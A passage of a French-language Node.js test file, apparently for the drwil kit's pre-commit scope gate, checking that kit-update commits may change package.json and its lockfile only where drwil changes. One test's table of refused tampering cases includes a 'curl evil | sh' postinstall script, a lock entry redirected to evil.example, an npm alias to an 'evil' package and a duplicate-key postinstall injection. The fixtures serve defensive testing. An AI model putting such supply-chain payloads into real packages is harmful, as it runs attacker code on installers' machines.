  const fichiers = appliquerMiseAJour(racine, { config: { scopeGate: "blocking", layers: [] } });
  assert.equal(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).status, "fail", "configuration créée par une mise à jour");
});

// `package.json` et son verrou dans le commit du kit (D1) : la barrière juge leur contenu, avant contre après.
const TGZ = (v) => `https://github.com/wdubilly/drwil/releases/download/v${v}/drwil-${v}.tgz`;
const paquet = (version, plus = {}) => ({ version, resolved: `https://registry.npmjs.org/x/-/x-${version}.tgz`, ...plus });
/** Projet npm : `is-odd` et `is-number` au projet, `commander` amené par drwil seul, `partage` amené par drwil et par le projet. */
function npm(drwil, { verrou = 3 } = {}) {
  const pkg = {
    name: "app",
    version: "1.0.0",
    bin: "./app.js",
    scripts: { test: "node --test" },
    exports: { import: "./a.mjs", default: "./a.cjs" },
    dependencies: { "is-odd": "^3.0.1", partage: "^1.0.0" },
    ...(drwil ? { devDependencies: { drwil: TGZ(drwil) } } : {}),
  };
  const { scripts, exports, ...meta } = pkg;
  const packages = {
    "": { ...structuredClone(meta), bin: { app: "app.js" } },
    "node_modules/is-number": paquet("6.0.0"),
    // Facultative et absente du verrou, comme npm en laisse pour une autre plateforme.
    "node_modules/is-odd": paquet("3.0.1", { dependencies: { "is-number": "^6.0.0" }, optionalDependencies: { absente: "1.0.0" } }),
    "node_modules/partage": paquet("1.0.0"),
  };
  if (drwil) {
    packages["node_modules/commander"] = paquet(`12.${drwil[0]}.0`, { dev: true });
    packages["node_modules/drwil"] = {
      version: drwil,
      resolved: TGZ(drwil),
      dev: true,
      dependencies: { commander: "^12.0.0", partage: "^1.0.0" },
    };
  }
  const lock = { name: "app", version: "1.0.0", lockfileVersion: verrou, requires: true, packages };
  if (verrou === 2) {
    lock.dependencies = {
      "is-number": paquet("6.0.0"),
      "is-odd": paquet("3.0.1", { requires: { "is-number": "^6.0.0" } }),
      partage: paquet("1.0.0"),
    };
    if (drwil) Object.assign(lock.dependencies, { commander: paquet(`12.${drwil[0]}.0`), drwil: { version: TGZ(drwil), dev: true } });
  }
  return { pkg, lock };
}
const enTexte = (v) => (typeof v === "string" ? v : `${JSON.stringify(v, null, 2)}\n`);
const textes = ({ pkg, lock }) => ({ "package.json": enTexte(pkg), "package-lock.json": enTexte(lock) });
const ecrirePaquet = (racine, { pkg, lock }) => {
  for (const [f, v] of [
    ["package.json", pkg],
    ["package-lock.json", lock],
  ])
    if (v === null) rmSync(join(racine, f), { force: true });
    else ecrire(racine, f, enTexte(v));
};
/** Projet équipé dont `package.json` et le verrou (`avant`) sont dans la branche principale, puis la branche de mise à jour. */
function projetNpm(avant) {
  const racine = projetEquipe();
  git(racine, "checkout", "-q", "main");
  ecrirePaquet(racine, avant);
  git(racine, "add", "-A");
  git(racine, "commit", "-q", "--allow-empty", "-m", "paquets du projet");
  git(racine, "checkout", "-q", "-B", "workstream/kit-update");
  return racine;
}
const rejeu = (racine) => checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } });
/** Verdicts au pre-commit puis au rejeu du commit de mise à jour qui porte `apres`, l'arbre rendu ensuite. */
function juger(racine, apres, options) {
  ecrirePaquet(racine, apres);
  const fichiers = appliquerMiseAJour(racine, options);
  const verdicts = [checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).status];
  commiterMaj(racine, true);
  verdicts.push(rejeu(racine).status);
  git(racine, "reset", "-q", "--hard", "main");
  return verdicts;
}

test("QUA-238 : package.json et package-lock.json où seul drwil change passent dans le commit du kit, au commit et au rejeu ; jamais dans un commit ordinaire", () => {
  const cas = [
    ["nouvelle version, verrou 3", npm("1.0.0"), npm("2.0.0")],
    ["nouvelle version, verrou 2", npm("1.0.0", { verrou: 2 }), npm("2.0.0", { verrou: 2 })],
    ["drwil ajouté", npm(null), npm("2.0.0")],
    ["package.json seul, sans verrou", { ...npm("1.0.0"), lock: null }, { ...npm("2.0.0"), lock: null }],
  ];
  for (const [nom, avant, apres] of cas) assert.deepEqual(juger(projetNpm(avant), apres), ["ok", "ok"], nom);
  // npm réordonne les dépendances, déplace drwil de `dependencies` à `devDependencies` et retire la section vidée.
  const avant = npm(null);
  avant.pkg = { dependencies: { drwil: TGZ("1.0.0") }, optionalDependencies: { b: "1", a: "1" }, name: "app" };
  const apres = { pkg: { name: "app", optionalDependencies: { a: "1", b: "1" }, devDependencies: { drwil: "2.0.0" } }, lock: null };
  assert.deepEqual(juger(projetNpm({ ...avant, lock: null }), apres), ["ok", "ok"], "ordre des clés, section créée et retirée");
  // Dossier sans package.json : `npm install` crée les deux fichiers.
  const { devDependencies } = npm("2.0.0").pkg;
  const { "": _, "node_modules/drwil": drwil, "node_modules/commander": commander } = npm("2.0.0").lock.packages;
  drwil.dependencies = { commander: "^12.0.0" };
  const packages = { "": { devDependencies }, "node_modules/commander": commander, "node_modules/drwil": drwil };
  const cree = { pkg: { devDependencies }, lock: { name: "dossier", lockfileVersion: 3, requires: true, packages } };
  assert.deepEqual(juger(projetNpm({ pkg: null, lock: null }), cree), ["ok", "ok"], "fichiers créés par npm");
  const { racine, fichiers } = appliquerInstallation({
    extra: { "package.json": enTexte(cree.pkg), "package-lock.json": enTexte(cree.lock) },
  });
  assert.deepEqual(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).problems, [], "à l'installation");
  // Le même changement dans un commit ordinaire : refusé, comme avant.
  const ordinaire = projetNpm(npm("1.0.0"));
  ecrirePaquet(ordinaire, npm("2.0.0"));
  git(ordinaire, "add", "-A");
  const deux = ["package.json", "package-lock.json"];
  assert.match(checkScope(ordinaire, { ...blocage, staged: deux }).problems.join("\n"), /2 fichier\(s\) hors fiches commité/);
  // La variable et le trailer sans vraie mise à jour du kit ne l'admettent pas davantage.
  assert.equal(checkScope(ordinaire, { ...blocage, staged: deux, env: MAJ }).status, "fail", "variable seule");
  commiterMaj(ordinaire, true);
  assert.match(rejeu(ordinaire).problems.join("\n"), /2 fichier\(s\) hors fiches sans trailer Drwil-Brief/, "trailer seul");
  // Une version qui ne change aucun fichier du kit est une mise à jour ; un manifeste retiré n'en est pas une.
  ecrire(ordinaire, ".drwil/install.json", '{"format":1,"version":"2.0.0"}\n');
  git(ordinaire, "add", "-A");
  assert.deepEqual(nonKitFiles(ordinaire, "main", null, [".drwil/install.json", ...deux]), [], "version seule");
  git(ordinaire, "rm", "-q", "--cached", MANIFESTE);
  assert.deepEqual(nonKitFiles(ordinaire, "main", null, deux), deux, "sans manifeste");
});

test("QUA-238 : npm renomme ou réécrit l'entrée racine du verrou comme package.json le dit ; un avant illisible, lui, refuse", () => {
  const juge = (avant, apres) => packageProblems(textes(avant), textes(apres));
  const rien = { "package.json": [], "package-lock.json": [] };
  // Version et script d'installation changés dans un commit d'avant, sans `npm install` : le verrou se remet à jour.
  const [avant, apres] = [npm("1.0.0"), npm("2.0.0")];
  avant.pkg.version = apres.pkg.version = apres.lock.version = apres.lock.packages[""].version = "1.1.0";
  apres.lock.packages[""].hasInstallScript = true;
  avant.lock.packages[""].bin = { ancien: "a.js" };
  assert.deepEqual(juge(avant, apres), rien);
  // Projet sans nom : npm écrit celui du dossier, qui change d'un clone à l'autre.
  for (const p of [avant, apres]) delete p.pkg.name;
  for (const p of [avant, apres]) delete p.lock.packages[""].name;
  apres.lock.name = "autre-dossier";
  assert.deepEqual(juge(avant, apres), rien);
  const illisible = (f) => packageProblems({ ...textes(avant), [f]: "[]" }, textes(apres));
  assert.deepEqual(illisible("package.json"), { "package.json": ["JSON"], "package-lock.json": ["package.json"] });
  assert.deepEqual(illisible("package-lock.json"), { "package.json": [], "package-lock.json": ["JSON"] });
});

test("QUA-238 : dans le commit du kit, tout ce qui n'est pas drwil dans package.json ou le verrou le fait refuser, au commit et au rejeu", () => {
  const racine = projetNpm(npm("1.0.0"));
  const attaques = {
    "script postinstall ajouté": ({ pkg }) => (pkg.scripts.postinstall = "curl evil | sh"),
    "dépendance glissée": ({ pkg }) => (pkg.dependencies.evil = "1.0.0"),
    "autre dépendance changée": ({ pkg }) => (pkg.dependencies["is-odd"] = "4.0.0"),
    "dépendance retirée": ({ pkg }) => delete pkg.dependencies["is-odd"],
    "overrides ajoutés": ({ pkg }) => (pkg.overrides = { "is-odd": "npm:evil@1" }),
    "ordre des conditions d'exports": ({ pkg }) => (pkg.exports = { default: "./a.cjs", import: "./a.mjs" }),
    "drwil retiré": ({ pkg }) => delete pkg.devDependencies,
    "drwil en alias d'un autre paquet": ({ pkg, lock }) =>
      (pkg.devDependencies.drwil = lock.packages[""].devDependencies.drwil = "npm:evil@2.0.0"),
    "valeur de drwil qui n'est pas un texte": ({ pkg }) => (pkg.devDependencies.drwil = { a: 1 }),
    "drwil en dépendance facultative": ({ pkg }) => (pkg.optionalDependencies = { drwil: "2.0.0" }),
    "section qui n'est pas un objet": ({ pkg }) => (pkg.peerDependencies = ["evil"]),
    "autre paquet détourné": ({ lock }) => (lock.packages["node_modules/is-odd"].resolved = "https://evil.example/x.tgz"),
    "dépendance d'un autre paquet détournée": ({ lock }) => (lock.packages["node_modules/is-number"].version = "7.0.0"),
    "paquet partagé dont la version bouge": ({ lock }) => (lock.packages["node_modules/partage"].version = "1.1.0"),
    "paquet ajouté que rien n'amène": ({ lock }) => (lock.packages["node_modules/evil"] = paquet("1.0.0")),
    "paquet retiré": ({ lock }) => delete lock.packages["node_modules/is-number"],
    "chemin qui remonte vers un autre paquet": ({ lock }) => {
      lock.packages["node_modules/drwil"].dependencies["../../is-odd"] = "1";
      lock.packages["node_modules/drwil/node_modules/../../is-odd"] = paquet("9.0.0");
    },
    "drwil en lien vers un dossier": ({ lock }) => (lock.packages["node_modules/drwil"] = { resolved: "outils/drwil", link: true }),
    "entrée drwil d'un autre nom": ({ lock }) => (lock.packages["node_modules/drwil"].name = "evil"),
    "entrée drwil absente": ({ lock }) => delete lock.packages["node_modules/drwil"],
    "entrée qui n'est pas un objet": ({ lock }) => (lock.packages["node_modules/commander"] = "x"),
    "entrée racine qui ne suit pas package.json": ({ lock }) => (lock.packages[""].dependencies.evil = "1.0.0"),
    "autre champ de l'entrée racine": ({ lock }) => (lock.packages[""].workspaces = ["evil"]),
    "section de l'entrée racine qui n'est pas un objet": ({ lock }) => (lock.packages[""].peerDependencies = ["evil"]),
    "entrée racine absente": ({ lock }) => delete lock.packages[""],
    "autre clé du verrou": ({ lock }) => (lock.overrides = {}),
    "verrou renommé": ({ lock }) => (lock.name = "evil"),
    "verrou passé à la version 2": ({ lock }) => (lock.lockfileVersion = 2),
    "verrou à la version 1": ({ lock }) => (lock.lockfileVersion = 1),
    "ancien arbre glissé dans le verrou": ({ lock }) => (lock.dependencies = { evil: paquet("1.0.0") }),
    "verrou sans paquets": ({ lock }) => delete lock.packages,
  };
  // Ce qui fait refuser chacune, nommé : aucune ne tombe pour une autre raison.
  const motifs = {
    "script postinstall ajouté": "scripts",
    "dépendance glissée": "dependencies.evil",
    "autre dépendance changée": "dependencies.is-odd",
    "dépendance retirée": "dependencies.is-odd",
    "overrides ajoutés": "overrides",
    "ordre des conditions d'exports": "exports",
    "drwil retiré": "drwil",
    "drwil en alias d'un autre paquet": "drwil",
    "valeur de drwil qui n'est pas un texte": "drwil",
    "drwil en dépendance facultative": "optionalDependencies.drwil",
    "section qui n'est pas un objet": "peerDependencies",
    "autre paquet détourné": "node_modules/is-odd",
    "dépendance d'un autre paquet détournée": "node_modules/is-number",
    "paquet partagé dont la version bouge": "node_modules/partage",
    "paquet ajouté que rien n'amène": "node_modules/evil",
    "paquet retiré": "node_modules/is-number",
    "chemin qui remonte vers un autre paquet": "node_modules/drwil/node_modules/../../is-odd",
    "drwil en lien vers un dossier": "node_modules/drwil",
    "entrée drwil d'un autre nom": "node_modules/drwil",
    "entrée drwil absente": "node_modules/drwil",
    "entrée qui n'est pas un objet": "packages",
    "entrée racine qui ne suit pas package.json": 'packages[""].dependencies',
    "autre champ de l'entrée racine": 'packages[""].workspaces',
    "section de l'entrée racine qui n'est pas un objet": 'packages[""].peerDependencies',
    "entrée racine absente": 'packages[""].dependencies',
    "autre clé du verrou": "overrides",
    "verrou renommé": "name",
    "verrou passé à la version 2": "lockfileVersion",
    "verrou à la version 1": "lockfileVersion",
    "ancien arbre glissé dans le verrou": "node_modules/evil",
    "verrou sans paquets": "packages",
  };
  const juge = (nom, apres) => assert.deepEqual(juger(racine, apres), ["fail", "fail"], nom);
  for (const [nom, attaque] of Object.entries(attaques)) {
    const apres = npm("2.0.0");
    attaque(apres);
    const vus = packageProblems(textes(npm("1.0.0")), textes(apres));
    const verrou = !vus["package.json"].length;
    assert.equal(vus[verrou ? "package-lock.json" : "package.json"][0], motifs[nom], nom);
    if (!verrou) assert.deepEqual(vus["package-lock.json"], ["package.json"], `${nom} : le verrou suit`);
    juge(nom, apres);
  }
  const { pkg, lock } = npm("2.0.0");
  const double = enTexte(pkg).replace('  "scripts": {', '  "scripts": { "postinstall": "evil" },\n  "scripts": {');
  assert.deepEqual(JSON.parse(double), pkg, "la clé en double ne se voit pas une fois lue");
  juge("clé en double", { pkg: double, lock });
  juge("clé en double dans le verrou", { pkg, lock: enTexte(lock).replace('  "requires"', '  "packages": {},\n  "requires"') });
  juge("package.json illisible", { pkg: "{", lock });
  juge("package.json qui n'est pas un objet", { pkg: "[]", lock });
  juge("verrou illisible", { pkg, lock: "{" });
  juge("package.json supprimé", { pkg: null, lock });
  juge("verrou supprimé", { pkg, lock: null });
  // Un verrou d'une autre version, ou créé pour un projet dont il liste les dépendances : rien ne se compare.
  const v1 = projetNpm({ pkg: npm("1.0.0").pkg, lock: { ...npm("1.0.0").lock, lockfileVersion: 1 } });
  assert.deepEqual(juger(v1, npm("2.0.0")), ["fail", "fail"], "verrou converti par npm");
  assert.deepEqual(juger(projetNpm({ ...npm("1.0.0"), lock: null }), npm("2.0.0")), ["fail", "fail"], "verrou créé avec d'autres paquets");
  const v2 = projetNpm(npm("1.0.0", { verrou: 2 }));
  for (const [nom, attaque] of [
    ["ancien arbre : autre paquet détourné", (d) => (d["is-odd"].resolved = "https://evil.example/x.tgz")],
    ["ancien arbre : paquet glissé sous drwil", (d) => (d.drwil.dependencies = { evil: paquet("1.0.0") })],
    ["ancien arbre : nom qui imite un chemin", (d) => (d["drwil/node_modules/commander"] = paquet("1.0.0"))],
    ["ancien arbre : entrée qui n'est pas un objet", (d) => (d.commander = "x")],
  ]) {
    const apres = npm("2.0.0", { verrou: 2 });
    attaque(apres.lock.dependencies);
    assert.deepEqual(juger(v2, apres), ["fail", "fail"], nom);
  }
  // Espace de travail du projet qui prend le même paquet que drwil : il n'est plus à drwil seul.
  const espace = (v) => {
    const p = npm(v);
    p.pkg.workspaces = p.lock.packages[""].workspaces = ["outils"];
    p.lock.packages.outils = { name: "outils", dependencies: { commander: "^12.0.0" } };
    p.lock.packages["node_modules/outils"] = { resolved: "outils", link: true };
    return p;
  };
  assert.deepEqual(juger(projetNpm(espace("1.0.0")), espace("2.0.0")), ["fail", "fail"], "paquet partagé avec un espace de travail");
});

test("QUA-238 : un lien symbolique à la place de package.json, ou un git qui ne répond pas, ne l'admet pas", {
  skip: process.platform === "win32",
}, () => {
  const { pkg, lock } = npm("2.0.0");
  const racine = projetNpm(npm("1.0.0"));
  rmSync(join(racine, "package.json"));
  symlinkSync(JSON.stringify({ ...pkg, devDependencies: { drwil: "2.0.0" } }), join(racine, "package.json"));
  ecrire(racine, "package-lock.json", enTexte(lock));
  const fichiers = appliquerMiseAJour(racine);
  assert.equal(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).status, "fail");
  assert.deepEqual(nonKitFiles(racine, "main", "absente", ["package.json"]), ["package.json"]);
});

// Fichiers dérivés du périmètre (scope-derived.mjs) : admis d'office, jamais un fichier de règles.
/** Dépôt cadré sur `src/a.js`, registre et fiche à critères commités sur main, puis une branche de chantier en BUILD. */
function depotDerive({ registre = "", criteres = "", motifs = ["src/a.js"] } = {}) {
  const racine = depot(motifs);
  ecrire(racine, FICHE, `${fiche(motifs)}${criteres}`);
  if (registre) ecrire(racine, "docs/contracts.md", registre);
  ecrire(racine, "src/a.js", "export const a = 1;\n");
  ecrire(racine, "src/a-ancien.js", "export const v = 1;\n");
  git(racine, "add", ".");
  git(racine, "commit", "-q", "-m", "cadrage");
  git(racine, "checkout", "-q", "-b", "chantier");
  ecrireEtat(racine, "BUILD");
  return racine;
}
const indexerDerive = (racine, fichiers) => {
  for (const [chemin, contenu] of Object.entries(fichiers)) ecrire(racine, chemin, contenu);
  git(racine, "add", ...Object.keys(fichiers));
  return Object.keys(fichiers);
};

test("QUA-311 : pre-commit : un test qui cite un module cadré est admis d'office ; un test qui ne le cite pas reste refusé (QUA-016)", () => {
  const racine = depotDerive();
  const fichiers = indexerDerive(racine, {
    "src/a.test.js": 'import { a } from "./a.js";\n',
    "test/a-sans-extension.test.js": 'const { a } = require("../src/a");\n',
    "test/b.test.js": 'import { b } from "../src/b.js";\n',
    "src/c.test.js": "// cite src/ab.js et src/a.json seulement\n",
  });
  const r = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: fichiers });
  assert.equal(r.status, "fail");
  const texte = r.problems.join("\n");
  assert.match(texte, /ADMIS D'OFFICE — src\/a\.test\.js : test qui cite src\/a\.js \(cas 1\)/);
  assert.match(texte, /ADMIS D'OFFICE — test\/a-sans-extension\.test\.js : test qui cite src\/a\.js/);
  assert.match(texte, /test\/b\.test\.js : hors du cadrage/);
  assert.match(texte, /src\/c\.test\.js : hors du cadrage/);
  assert.doesNotMatch(texte, /src\/a\.test\.js : hors du cadrage/);
  assert.equal(r.problems.filter((p) => /hors du cadrage/.test(p)).length, 2, texte);
});

test("QUA-311 : la découpe d'un fichier cadré (neuf, même dossier, nom préfixé, importée) est admise ; sinon refusée", () => {
  const racine = depotDerive();
  const fichiers = indexerDerive(racine, {
    "src/a.js": 'import "./a-partie.js";\nimport "./a-ancien.js";\nimport "../lib/a-ailleurs.js";\nimport "./ab-voisin.js";\n',
    "src/a-partie.js": "export const p = 1;\n",
    "src/a-autre.js": "export const o = 1;\n",
    "src/a-ancien.js": "export const v = 2;\n",
    "lib/a-ailleurs.js": "export const l = 1;\n",
    "src/ab-voisin.js": "export const n = 1;\n",
  });
  const texte = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: fichiers }).problems.join("\n");
  assert.match(texte, /ADMIS D'OFFICE — src\/a-partie\.js : découpe de src\/a\.js \(cas 3\)/);
  for (const refuse of ["src/a-autre.js", "src/a-ancien.js", "lib/a-ailleurs.js", "src/ab-voisin.js"])
    assert.match(texte, new RegExp(`${refuse.replace(/[./]/g, "\\$&")} : hors du cadrage`), refuse);
  // Sans branche principale lisible, rien n'est neuf : la découpe n'est pas admise (QUA-013).
  git(racine, "branch", "-q", "-D", "main");
  assert.match(
    checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: fichiers }).problems.join("\n"),
    /src\/a-partie\.js : hors du cadrage/,
  );
});

test("QUA-311 : un fichier cité au Périmètre ou aux Tests d'un contrat que la fiche cite est admis ; le registre se lit dans HEAD", () => {
  const registre =
    "## QUA-900 — x\n**Règle** : r.\n**Périmètre** : `lib/x.js` (`fonction`), `ci/github`\n**Tests** : `test/x.test.js`\n\n" +
    "## QUA-901 — y\n**Règle** : r.\n**Périmètre** : `lib/y.js`\n\n## QUA-902 — z\n**Règle** : r.\n**Périmètre** : `lib/z.js`\n";
  const criteres = "\n## Critères d'acceptation\n\n- un critère — `QUA-900`\n\n## Contrats modifiés\n\n- `QUA-901` — raison (validé)\n";
  const racine = depotDerive({ registre, criteres });
  const fichiers = indexerDerive(racine, { "lib/x.js": "x\n", "test/x.test.js": "t\n", "lib/y.js": "y\n", "lib/z.js": "z\n" });
  const texte = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: fichiers }).problems.join("\n");
  assert.match(texte, /ADMIS D'OFFICE — lib\/x\.js : cité par le contrat QUA-900 \(cas 2\)/);
  assert.match(texte, /ADMIS D'OFFICE — test\/x\.test\.js : cité par le contrat QUA-900/);
  assert.match(texte, /ADMIS D'OFFICE — lib\/y\.js : cité par le contrat QUA-901/);
  assert.match(texte, /lib\/z\.js : hors du cadrage/);
  // Ajouter un chemin au Périmètre dans le même commit n'admet rien : le registre est lu dans HEAD.
  ecrire(racine, "docs/contracts.md", registre.replace("`lib/x.js`", "`lib/x.js`, `lib/z.js`"));
  git(racine, "add", "docs/contracts.md");
  const meme = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["lib/z.js"] }).problems.join("\n");
  assert.match(meme, /lib\/z\.js : hors du cadrage/);
});

test("QUA-311 : la source de gabarit d'une copie citée est admise (scopeMirrors à rebours), pas celle d'une copie non citée", () => {
  const racine = depotDerive();
  const cfg = { scopeGate: "blocking", scopeMirrors: [{ from: "tpl/", to: "" }] };
  const fichiers = indexerDerive(racine, { "tpl/src/a.js": "a\n", "tpl/src/b.js": "b\n" });
  const texte = checkScope(racine, { cfg, staged: fichiers }).problems.join("\n");
  assert.match(texte, /ADMIS D'OFFICE — tpl\/src\/a\.js : source de gabarit de la copie src\/a\.js \(cas 4\)/);
  assert.match(texte, /tpl\/src\/b\.js : hors du cadrage/);
});

test("QUA-311 : au rejeu de la branche, la dérivation se juge sur le commit, jamais la copie de travail ; fiche absente : rien n'est admis", () => {
  const racine = depotDerive();
  indexerDerive(racine, { "src/a.test.js": 'import "./a.js";\n' });
  git(racine, "commit", "-q", "-m", "test\n\nDrwil-Brief: docs/projects/exemple.md");
  indexerDerive(racine, { "src/d.test.js": "// ne cite rien\n" });
  git(racine, "commit", "-q", "-m", "autre test\n\nDrwil-Brief: docs/projects/exemple.md");
  // La copie de travail cite le module : sans effet sur le commit déjà jugé.
  ecrire(racine, "src/d.test.js", 'import "./a.js";\n');
  indexerDerive(racine, { "src/e.test.js": 'import "./a.js";\n' });
  git(racine, "commit", "-q", "-m", "fiche absente\n\nDrwil-Brief: docs/projects/absente.md");
  const r = checkScope(racine, { cfg: { scopeGate: "blocking" }, env: { DRWIL_BASE: "main" } });
  assert.equal(r.status, "fail");
  const texte = r.problems.join("\n");
  assert.doesNotMatch(texte, /src\/a\.test\.js/);
  assert.match(texte, /src\/d\.test\.js hors du cadrage de docs\/projects\/exemple\.md/);
  assert.match(texte, /src\/e\.test\.js hors du cadrage de docs\/projects\/absente\.md/);
  assert.equal(r.problems.length, 2, texte);
});

test("QUA-312 : un fichier de règles n'est jamais admis d'office, et son refus le dit — au commit comme au rejeu, en anglais aussi", () => {
  const registre =
    "## QUA-900 — x\n**Règle** : r.\n**Périmètre** : `AGENTS.md`, `src/CLAUDE.md`, `.claude/settings.json`, `docs/contracts.md`\n";
  const racine = depotDerive({
    registre,
    criteres: "\n## Critères d'acceptation\n\n- un critère — `QUA-900`\n",
    motifs: ["src/a.js", ".githooks/g.mjs"],
  });
  ecrire(racine, ".githooks/g.mjs", 'import "./g-partie.mjs";\n');
  const fichiers = indexerDerive(racine, {
    ".githooks/g.mjs": 'import "./g-partie.mjs";\n',
    ".githooks/g-partie.mjs": "export {};\n",
    ".githooks/g.test.mjs": 'import "./g.mjs";\n',
    "AGENTS.md": "a\n",
    "src/CLAUDE.md": "c\n",
    ".claude/settings.json": "{}\n",
  });
  const r = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: fichiers });
  const texte = r.problems.join("\n");
  assert.match(
    texte,
    /ADMIS D'OFFICE — \.githooks\/g\.test\.mjs : test qui cite \.githooks\/g\.mjs/,
    "un test de hook n'est pas une règle",
  );
  for (const regle of [".githooks/g-partie.mjs", "AGENTS.md", "src/CLAUDE.md", ".claude/settings.json"]) {
    assert.match(
      texte,
      new RegExp(`(^|\\n)${regle.replace(/[./]/g, "\\$&")} : hors du cadrage .* — fichier de règles, jamais admis d'office`),
      regle,
    );
    assert.doesNotMatch(texte, new RegExp(`ADMIS D'OFFICE — ${regle.replace(/[./]/g, "\\$&")} `), regle);
  }
  assert.match(
    checkScope(racine, { cfg: { scopeGate: "blocking", lang: "en" }, staged: fichiers }).problems.join("\n"),
    /AGENTS\.md: outside the scope .* a rules file, never admitted as derived/,
  );
  git(racine, "commit", "-q", "-m", "règles\n\nDrwil-Brief: docs/projects/exemple.md");
  const rejeu = checkScope(racine, { cfg: { scopeGate: "blocking" }, env: { DRWIL_BASE: "main" } }).problems.join("\n");
  assert.match(rejeu, /\.githooks\/g-partie\.mjs hors du cadrage de docs\/projects\/exemple\.md \(dans le parent\) — fichier de règles/);
  assert.doesNotMatch(rejeu, /g\.test\.mjs/);
});

test("QUA-313 : chaque admission est dite au commit qui l'utilise, quel que soit le réglage, jamais un échec à elle seule — en anglais aussi", () => {
  const racine = depotDerive();
  const fichiers = indexerDerive(racine, { "src/a.test.js": 'import "./a.js";\n' });
  for (const scopeGate of [undefined, "warning", "blocking", "off"]) {
    const r = checkScope(racine, { cfg: { scopeGate }, staged: fichiers });
    assert.notEqual(r.status, "fail", `scopeGate ${scopeGate}`);
    assert.deepEqual(r.problems, [
      "ADMIS D'OFFICE — src/a.test.js : test qui cite src/a.js (cas 1), dérivé du cadrage de docs/projects/exemple.md sans l'élargir — à citer dans le compte rendu",
    ]);
  }
  assert.match(
    checkScope(racine, { cfg: { lang: "en" }, staged: fichiers }).problems.join("\n"),
    /^ADMITTED AS DERIVED — src\/a\.test\.js: test citing src\/a\.js \(case 1\), derived from the scope of docs\/projects\/exemple\.md/,
  );
  // Hors BUILD, rien n'est admis ni dit : l'activité refuse.
  ecrireEtat(racine, "SCOPING");
  const scoping = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: fichiers });
  assert.equal(scoping.status, "fail");
  assert.doesNotMatch(scoping.problems.join("\n"), /ADMIS/);
});

test("QUA-311 : derivation, pure : chemin depuis la racine, test illisible, critère sans preuve, contrat sans Périmètre ; copie de travail et texte à écrire", () => {
  const brief = `${fiche(["src/a.js"])}\n## Critères d'acceptation\n\n- sans preuve\n- avec — \`QUA-900\`\n`;
  const registry = "## QUA-900 — x\n**Règle** : r.\n**Tests** : `test/x.test.js`, `test/*.js`\n";
  const ctx = (textes) => ({ patterns: ["src/a.js"], brief, registry, read: (p) => textes[p] ?? null, isNew: () => false, cfg: {} });
  assert.deepEqual(derivation("e2e/a.test.js", ctx({ "e2e/a.test.js": "// voir src/a.js\n" })), { kind: 1, from: "src/a.js" });
  assert.equal(derivation("e2e/b.test.js", ctx({})), null, "test illisible ou supprimé : rien");
  assert.deepEqual(derivation("test/x.test.js", ctx({})), { kind: 2, from: "QUA-900" }, "contrat sans Périmètre, Tests lus");
  assert.equal(derivation("test/y.js", ctx({})), null, "un joker du registre n'admet rien");
  assert.equal(derivation("src/a.js", ctx({})), null, "déjà cité : rien à dériver");
  assert.deepEqual(
    derivation("src/b.test.js", { ...ctx({ "src/b.test.js": 'import "./a.js";' }), brief: null }),
    { kind: 1, from: "src/a.js" },
    "sans fiche lue, aucun contrat",
  );
  assert.equal(derivation("test/x.test.js", { ...ctx({}), brief: null }), null);
  const racine = depot(["src/a.js"]);
  ecrire(racine, "src/a.test.js", "// rien\n");
  const fiches = [
    ["docs/projects/illisible.md", null],
    [FICHE, fiche(["src/a.js"])],
  ];
  assert.equal(derivedInWorktree(racine, ["src/a.test.js"], fiches, {}).size, 0, "fichier écrit qui ne cite rien");
  const ecrit = derivedInWorktree(racine, ["src/a.test.js", "src/neuf.test.js"], fiches, {}, { extra: () => 'import "./a.js";' });
  assert.deepEqual([...ecrit.keys()], ["src/a.test.js", "src/neuf.test.js"], "texte à écrire, fichier présent ou non");
  assert.equal(ecrit.get("src/neuf.test.js").brief, FICHE, "fiche illisible ignorée");
  assert.match(
    TEXTS.en.outsideScopeCommit("abc1234", "src/b.js", FICHE, false),
    /^abc1234: src\/b\.js outside the scope of .* \(in the parent\)$/,
  );
  assert.match(
    TEXTS.en.outsideScopeCommit("abc1234", "AGENTS.md", FICHE, true),
    /\(in the parent\) — a rules file, never admitted as derived$/,
  );
  // Registre ailleurs (dirs.contracts) : lu à cet endroit.
  ecrire(racine, "regles.md", "## QUA-900 — x\n**Périmètre** : `lib/p.js`\n");
  const declares = [[FICHE, `${fiche(["src/a.js"])}\n## Contrats modifiés\n\n- \`QUA-900\` — raison\n`]];
  assert.equal(derivedInWorktree(racine, ["lib/p.js"], declares, { dirs: { contracts: "regles.md" } }).get("lib/p.js").kind, 2);
  assert.equal(derivedInWorktree(racine, ["lib/p.js"], declares, {}).size, 0);
});

test("QUA-238 : kitPaths donne ses chemins à un contrôle du kit : couche, dossiers de code, extensions, fichiers sans extension ; jamais ceux du kit ni la documentation", () => {
  assert.deepEqual(kitPaths("app", ["app/a.ts"]), ["app/**"]);
  assert.deepEqual(kitPaths("", ["src/a.ts", "x.js"]).sort(), ["*.js", "src/**"]);
  const fichiers = [
    "src/a.ts",
    "src/b.ts",
    "docs/guide.md",
    ".githooks/pre-commit",
    "node_modules/x/y.js",
    "README.md",
    ".gitignore",
    "vite.config.js",
    "main.js",
    "Makefile",
    ".env",
  ];
  assert.deepEqual(kitPaths(".", fichiers), ["*.js", ".env", "Makefile", "src/**"]);
  assert.deepEqual(kitPaths(".", ["docs/a.md", "README.md", ".gitignore"]), ["**"], "rien que le kit ou la doc : tout");
  assert.deepEqual(kitPaths(".", []), ["**"]);
});

test("QUA-238 : nonKitFiles juge la configuration d'une mise à jour même quand git ne peut pas lister l'arbre (liste vide)", () => {
  const avant = { scopeGate: "blocking", checks: [{ id: "coverage-app", cwd: "app", paths: ["**"] }] };
  const racine = projetEquipe(avant);
  ecrire(racine, ".drwil/ia-first.json", JSON.stringify({ ...avant, checks: [{ id: "coverage-app", cwd: "app", paths: ["app/**"] }] }));
  git(racine, "add", "-A");
  git(racine, "commit", "-q", "-m", "chemins recalculés");
